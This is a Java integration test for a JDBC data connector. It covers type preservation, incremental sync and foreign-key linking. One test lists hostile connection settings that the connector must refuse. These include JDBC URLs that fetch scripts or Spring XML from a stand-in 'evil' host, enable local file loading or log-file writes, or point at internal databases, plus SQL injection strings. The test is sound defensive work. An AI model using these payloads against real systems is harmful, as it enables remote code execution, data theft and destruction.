package com.nexoai.ontology.connector;

import com.nexoai.ontology.support.SourceDatabase;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.springframework.jdbc.core.JdbcTemplate;
import tools.jackson.databind.JsonNode;

import java.util.HashMap;
import java.util.List;
import java.util.Map;

import static org.assertj.core.api.Assertions.assertThat;

class JdbcConnectorIT extends ConnectorTest {

    private JdbcTemplate shop;

    @BeforeEach
    void tables() {
        SourceDatabase.start(NETWORK);
        shop = SourceDatabase.jdbc();
        shop.execute("DROP SCHEMA IF EXISTS crm CASCADE; CREATE SCHEMA crm; CREATE SEQUENCE crm.counter");
        shop.execute("CREATE TABLE crm.customers (id bigint PRIMARY KEY, name text, balance numeric(30,10), rating real, tags text[], extra jsonb,"
                + " born date, seen timestamptz, updated_at timestamptz NOT NULL DEFAULT now(), referred_by bigint REFERENCES crm.customers)");
        shop.execute("CREATE TABLE crm.orders (id uuid PRIMARY KEY DEFAULT gen_random_uuid(), no text, customer_id bigint REFERENCES crm.customers)");
    }

    private Map<String, Object> table(String table, String... more) {
        Map<String, Object> config = new HashMap<>(Map.of("url", SourceDatabase.url(), "username", "reader", "password", "s0urce-passw0rd", "table", table, "idColumn", "id"));
        for (int i = 0; i < more.length; i += 2) config.put(more[i], more[i + 1]);
        return config;
    }

    @Test
    void types_survive_without_loss() {
        w.type("Customer", "name:STRING", "balance:DECIMAL", "rating:FLOAT", "tags:ARRAY", "extra:JSON", "born:DATE", "seen:DATETIME");
        shop.execute("INSERT INTO crm.customers VALUES (9007199254740993, 'Zoë', 12345678901234567890.1234567890, 1.1, '{a,b}', '{\"n\": 0.1}', '1999-12-31', '2026-03-29 02:30:00+02')");
        String source = source("crm", "JDBC", "Customer", table("crm.customers"), Map.of());
        assertThat(tenant.api().post("/api/v1/connectors/" + source + "/test", null).json().path("message").asString()).contains("PostgreSQL").contains("10 columns");
        assertRun(sync(source), "SUCCESS", 1, 0, 0, 0, 0);
        JsonNode p = w.search("Customer", "").at("/items/0/properties");
        assertThat(p.path("balance").decimalValue()).isEqualByComparingTo("12345678901234567890.1234567890");
        assertThat(p.path("rating").asString()).isEqualTo("1.1");
        assertThat(p.path("tags").toString()).isEqualTo("[\"a\",\"b\"]");
        assertThat(p.at("/extra/n").asString()).isEqualTo("0.1");
        assertThat(p.path("born").asString()).isEqualTo("1999-12-31");
        assertThat(p.path("seen").asString()).isEqualTo("2026-03-29T00:30:00.000Z");
        assertRun(sync(source), "SUCCESS", 0, 0, 1, 0, 0);
    }

    @Test
    void a_cursor_column_limits_later_loads() {
        w.type("Customer", "name:STRING");
        shop.execute("INSERT INTO crm.customers (id, name, updated_at) SELECT i, 'C' || i, '2026-01-01'::timestamptz + i * interval '1 minute' FROM generate_series(1, 120) i");
        String source = source("crm", "JDBC", "Customer", table("crm.customers", "cursorColumn", "updated_at"), Map.of());
        assertRun(sync(source), "SUCCESS", 120, 0, 0, 0, 0);
        shop.execute("UPDATE crm.customers SET name = 'New', updated_at = now() WHERE id = 7");
        JsonNode second = sync(source);
        assertRun(second, "SUCCESS", 0, 1, 1, 0, 0);   // the row with the highest value is read again
        shop.execute("DELETE FROM crm.customers WHERE id = 8");
        assertThat(sync(source).path("deleted").asInt()).isZero();
        assertThat(sync(source, Map.of("full", true)).path("deleted").asInt()).isEqualTo(1);
    }

    @Test
    void foreign_keys_become_links_in_either_order() {
        String customer = w.type("Customer", "name:STRING"), order = w.type("Order", "no:STRING");
        w.linkType("placed", customer, order, "ONE_TO_MANY");
        w.linkType("referred", customer, customer, "ONE_TO_MANY");
        shop.execute("INSERT INTO crm.customers (id, name) VALUES (1, 'A'), (2, 'B'), (3, 'C')");
        shop.execute("UPDATE crm.customers SET referred_by = CASE id WHEN 1 THEN 3 WHEN 3 THEN 1 END");   // a cycle
        shop.execute("INSERT INTO crm.orders (no, customer_id) VALUES ('o1', 1), ('o2', 1), ('o3', 2), ('o4', NULL)");
        String customers = source("customers", "JDBC", "Customer", table("crm.customers"), Map.of(
                "linkMappings", List.of(Map.of("field", "referred_by", "linkType", "referred", "incoming", true))));
        String orders = source("orders", "JDBC", "Order", table("crm.orders"), Map.of());
        JsonNode proposal = tenant.api().get("/api/v1/connectors/" + orders + "/schema").expect(200).json();
        assertThat(proposal.at("/references/0/table").asString()).isEqualTo("crm.customers");
        assertThat(proposal.path("proposedLinks").size()).isEqualTo(1);
        assertThat(proposal.at("/proposedLinks/0/linkType").asString()).isEqualTo("placed");
        tenant.api().patch("/api/v1/connectors/" + orders, Map.of("linkMappings", proposal.path("proposedLinks"))).expect(200);

        sync(orders);   // before the customers exist
        assertThat(links()).isZero();
        sync(customers);
        assertThat(linked("o1")).isEqualTo("A");
        assertThat(linked("o2")).isEqualTo("A");
        assertThat(linked("o3")).isEqualTo("B");
        assertThat(links()).isEqualTo(5);

        shop.execute("UPDATE crm.orders SET customer_id = 3 WHERE no = 'o1'");
        shop.execute("UPDATE crm.orders SET customer_id = NULL WHERE no = 'o3'");
        sync(orders);
        assertThat(linked("o1")).isEqualTo("C");
        assertThat(linked("o3")).isNull();
        assertThat(links()).isEqualTo(4);
        assertThat(ownerJdbc.queryForObject("SELECT count(*) FROM pending_links WHERE tenant_id = ?", Integer.class, tenant.id())).isZero();
    }

    private long links() {
        return ownerJdbc.queryForObject("SELECT count(*) FROM object_links WHERE tenant_id = ?", Long.class, tenant.id());
    }

    private String linked(String order) {
        return ownerJdbc.queryForList("""
                SELECT c.properties ->> 'name' FROM object_links l JOIN ontology_objects c ON c.id = l.source_id JOIN ontology_objects o ON o.id = l.target_id
                 WHERE o.tenant_id = ? AND o.properties ->> 'no' = ?
                """, String.class, tenant.id(), order).stream().findFirst().orElse(null);
    }

    @Test
    void only_harmless_connections_are_possible() {
        w.type("Customer", "name:STRING");
        String port = String.valueOf(POSTGRES.getMappedPort(5432));
        for (Map<String, Object> config : List.of(
                table("crm.customers", "url", "jdbc:postgresql://localhost:" + port + "/nexo_test"),        // the platform's own database
                table("crm.customers", "url", "jdbc:postgresql://127.0.0.1:5432/x"),
                table("crm.customers", "url", "jdbc:h2:mem:x;INIT=RUNSCRIPT FROM 'http://evil/x.sql'"),
                table("crm.customers", "url", "jdbc:mysql://example.com/x?allowLoadLocalInfile=true"),
                table("crm.customers", "url", SourceDatabase.url() + "?socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext&socketFactoryArg=http://evil/x.xml"),
                table("crm.customers", "url", SourceDatabase.url() + "?loggerFile=/tmp/x"),
                table("crm.customers", "url", "jdbc:postgresql://a,localhost/x"),
                table("crm.customers; DROP TABLE crm.orders"),
                table("crm.customers", "query", "SELECT 1"),
                query("DELETE FROM crm.customers"), query("SELECT 1; DROP TABLE crm.orders"),
                table("crm.customers", "idColumn", ""))) {
            tenant.api().post("/api/v1/connectors", Map.of("apiName", "x", "connectorType", "JDBC", "targetObjectType", "Customer", "config", config)).expect(422);
        }
        // What gets through the checks still runs in a read-only transaction with a time limit
        assertThat(error(query("WITH d AS (DELETE FROM crm.customers RETURNING *) SELECT * FROM d"))).isNotEmpty();
        assertThat(error(query("SELECT 1 AS id, nextval('crm.counter')"))).isNotEmpty();
        Map<String, Object> slow = query("SELECT 1 AS id, pg_sleep(5)::text AS name");
        slow.put("timeoutSeconds", 1);
        assertThat(error(slow)).contains("statement timeout");
        Map<String, Object> wrongPassword = table("crm.customers", "password", "wr0ng-one");
        assertThat(error(wrongPassword)).contains("password authentication failed").doesNotContain("wr0ng-one");
    }

    private Map<String, Object> query(String sql) {
        Map<String, Object> config = table("x", "query", sql);
        config.remove("table");
        return config;
    }

    private String error(Map<String, Object> config) {
        String source = source("s" + java.util.UUID.randomUUID().toString().substring(0, 6), "JDBC", "Customer", config, Map.of());
        JsonNode run = sync(source);
        assertThat(run.path("status").asString()).isEqualTo("FAILED");
        tenant.api().delete("/api/v1/connectors/" + source).expect(204);
        return run.path("error").asString();
    }
}
